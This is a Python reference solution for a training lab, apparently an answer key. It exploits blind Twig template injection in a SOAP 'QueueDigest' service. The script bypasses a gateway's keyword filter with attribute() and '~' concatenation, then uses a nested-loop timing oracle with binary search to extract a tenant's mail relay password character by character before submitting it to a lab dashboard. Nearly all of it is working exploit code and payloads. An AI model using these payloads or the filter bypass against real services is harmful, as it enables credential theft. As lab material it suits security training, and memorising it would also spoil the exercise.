#!/usr/bin/env python3
"""SOAP-VH-03 Digest queue: the same answer, a different time. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590

TemplateService v2 QueueDigest always answers <accepted>true</accepted> and swallows render errors, but it
renders the digest (Twig, with the tenant's mail relay settings) before it answers. A condition that runs a
nested loop only when it holds makes the answer slow exactly when the condition is true. The script calibrates
that oracle, gets past the XML gateway (no "password", "mail_relay" or "[") with attribute() and names joined by
~, reads one character at a time with slice() and a binary search over 0-9a-z (about six digests a character),
and submits the password on the lab page.
Python 3 standard library only. Exit status 0: the dashboard accepted the password; 1: a step was blocked (the
patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import statistics
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

LAB_ID = "api-soap-vh-digest-timing"
SERVICE = "/soap/v2/TemplateService"
NS = "urn:nexaflow:templates:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"       # sorted: digits before letters
LENGTH = 8
# tenant.mail_relay.password without the words or the brackets the gateway refuses
PASSWORD = "attribute(attribute(tenant,'mail_'~'relay'),'pass'~'word')"
SLOW = "{% for a in 1..40000 %}{% for b in 1..1000 %}{% endfor %}{% endfor %}"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class Browser:
    """A cookie-keeping browser session for HTML forms with a CSRF token."""

    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


class NexaFlow(Browser):
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        super().__init__(app)
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def queue(nf: NexaFlow, body: str) -> tuple[SoapAnswer, float]:
    """Queue a digest; returns the answer and the seconds it took."""
    request = (f'<t:QueueDigest xmlns:t="{NS}"><subject>Approvals waiting</subject>'
               f"<body>{html.escape(body, quote=False)}</body></t:QueueDigest>")
    started = time.perf_counter()
    answer = nf.soap("QueueDigest", request)
    return answer, time.perf_counter() - started


class Oracle:
    """A condition holds when the digest that loops only if it holds takes clearly longer to queue."""

    def __init__(self, nf: NexaFlow):
        self.nf, self.checks = nf, 0
        self.fast = self.slow = self.threshold = 0.0

    def time(self, condition: str) -> float:
        answer, seconds = queue(self.nf, "{%% if %s %%}%s{%% endif %%}" % (condition, SLOW))
        self.checks += 1
        if answer.fault is not None or answer.value("accepted") != "true":
            raise Blocked(f"step 2: the digest was not accepted ({answer.status}: {answer.fault})")
        return seconds

    def calibrate(self) -> None:
        slow = [self.time("1 == 1") for _ in range(3)]
        fast = [self.time("1 == 2") for _ in range(3)]
        self.slow, self.fast = statistics.median(slow), statistics.median(fast)
        self.threshold = (self.slow + self.fast) / 2
        if self.slow < 3 * self.fast or self.slow - self.fast < 0.4:
            raise Blocked(f"step 2: queueing takes the same time whatever the template does "
                          f"(true {self.slow:.2f} s, false {self.fast:.2f} s)")

    def holds(self, condition: str) -> bool:
        seconds = self.time(condition)
        margin = (self.slow - self.fast) / 4
        if abs(seconds - self.threshold) < margin:              # too close to call: ask twice more
            seconds = statistics.median([seconds, self.time(condition), self.time(condition)])
        return seconds > self.threshold


def extract(oracle: Oracle) -> str:
    """Binary search, one character at a time: char >= c holds exactly when the character is c or later."""
    found = ""
    for i in range(LENGTH):
        low, high = 0, len(ALPHABET) - 1
        while low < high:
            mid = (low + high + 1) // 2
            if oracle.holds(f"{PASSWORD}|slice({i},1) >= '{ALPHABET[mid]}'"):
                low = mid
            else:
                high = mid - 1
        found += ALPHABET[low]
        print(f"    {found}")
    return found


def submit(academy: str, secret: str) -> bool:
    """Submit the password on the lab page, the way the dashboard's form does, and read the lab's status."""
    dashboard = Browser(academy)
    try:
        dashboard.post_form(f"/labs/{LAB_ID}/submit", {"secret": secret}, csrf_from=f"/labs/{LAB_ID}")
        for _ in range(20):
            status = json.loads(dashboard.page(f"/api/labs/{LAB_ID}/status"))
            if status.get("solved"):
                return True
            time.sleep(0.5)
    except (urllib.error.URLError, ValueError, AttributeError) as exc:
        raise Blocked(f"step 4: the dashboard at {academy} did not take the answer ({exc})") from None
    return False


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The answer is always the same; the gateway refuses the obvious names.
    legit, seconds = queue(nf, "{{ approvals|length }} requests are waiting for {{ approver.full_name }}.")
    broken, broken_s = queue(nf, "{{ approvals|nosuchfilter }}")
    blocked, _ = queue(nf, "{{ tenant.mail_relay.password }}")
    print(f"[1] valid digest: accepted={legit.value('accepted')} ({seconds:.2f} s); broken digest: "
          f"accepted={broken.value('accepted')} ({broken_s:.2f} s); direct reference: HTTP {blocked.status}, "
          f"rule {blocked.headers.get('X-Firewall-Rule')}")

    # 2. The time is the answer: a loop that runs only when the condition holds.
    oracle = Oracle(nf)
    oracle.calibrate()
    print(f"[2] calibrated: true {oracle.slow:.2f} s, false {oracle.fast:.2f} s, threshold {oracle.threshold:.2f} s")
    if not oracle.holds(f"{PASSWORD}|length == {LENGTH}"):
        raise Blocked("step 2: the template context holds no relay password of that length")
    print(f"[2] {PASSWORD}|length == {LENGTH}: slow, so it holds")

    # 3. Extract the password, then confirm it with ==.
    secret = extract(oracle)
    if not oracle.holds(f"{PASSWORD} == '{secret}'"):
        raise Blocked(f"step 3: the extracted value {secret} does not match")
    print(f"[3] relay password {secret} ({oracle.checks} digests, confirmed with ==)")

    # 4. Submit it on the dashboard.
    if not submit(args.academy, secret):
        raise Blocked("step 4: the dashboard did not accept the password")
    print("[4] submitted on the lab page: accepted, lab solved")
    return secret


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--academy", default="http://127.0.0.1:8590", help="training dashboard base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        secret = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the mail relay password is {secret}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
